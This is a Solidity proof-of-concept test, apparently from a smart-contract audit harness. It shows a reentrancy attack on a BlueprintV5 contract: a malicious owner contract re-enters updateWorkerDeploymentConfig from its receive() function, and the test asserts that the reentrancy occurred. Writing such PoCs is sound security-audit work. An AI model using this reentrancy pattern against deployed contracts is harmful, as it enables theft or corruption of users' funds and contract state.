// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract MaliciousOwner_9114_L05_r4 {
    BlueprintV5 public blueprint;
    address public token;
    bytes32 public projectId;
    bytes32 public requestID;
    uint256 public reenterCount;
    bool public attacking;
    bool public attackCallSucceeded;

    constructor(BlueprintV5 _bp) {
        blueprint = _bp;
    }

    function setToken(address _token) external {
        token = _token;
    }

    function createAgent(bytes32 _projectId, string memory base64Proposal, string memory serverURL) external {
        projectId = _projectId;
        blueprint.createAgentWithToken(_projectId, base64Proposal, address(0), serverURL, token);
        requestID = blueprint.getLatestDeploymentRequestID(address(this));
    }

    function attack() external {
        attacking = true;
        (bool ok,) = address(blueprint).call{value: 1 ether}(
            abi.encodeWithSignature(
                "updateWorkerDeploymentConfig(address,bytes32,bytes32,string)",
                token, projectId, requestID, "reentrant-config"
            )
        );
        attacking = false;
        attackCallSucceeded = ok;
    }

    receive() external payable {
        if (attacking && reenterCount < 3) {
            reenterCount++;
            blueprint.updateWorkerDeploymentConfig(token, projectId, requestID, "reentrant-config");
        }
    }
}

contract Exploit_9114_L05_r4 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100e18);

        MaliciousOwner_9114_L05_r4 owner = new MaliciousOwner_9114_L05_r4(blueprint);
        owner.setToken(address(mockToken));

        mockToken.mint(address(owner), 1000e18);
        vm.deal(address(owner), 10 ether);

        _attacker(address(owner));
        _measureToken(address(mockToken));

        vm.prank(address(owner));
        mockToken.approve(address(blueprint), type(uint256).max);

        owner.createAgent(projectId, "base64Proposal", "serverURL");
        bytes32 requestID = owner.requestID();

        vm.prank(workerAddress);
        blueprint.submitDeploymentRequest(projectId, requestID);

        vm.prank(workerAddress);
        blueprint.submitProofOfDeployment(projectId, requestID, "proof");

        owner.attack();

        assertGt(owner.reenterCount(), 0, "reentrancy did not occur");
    }
}
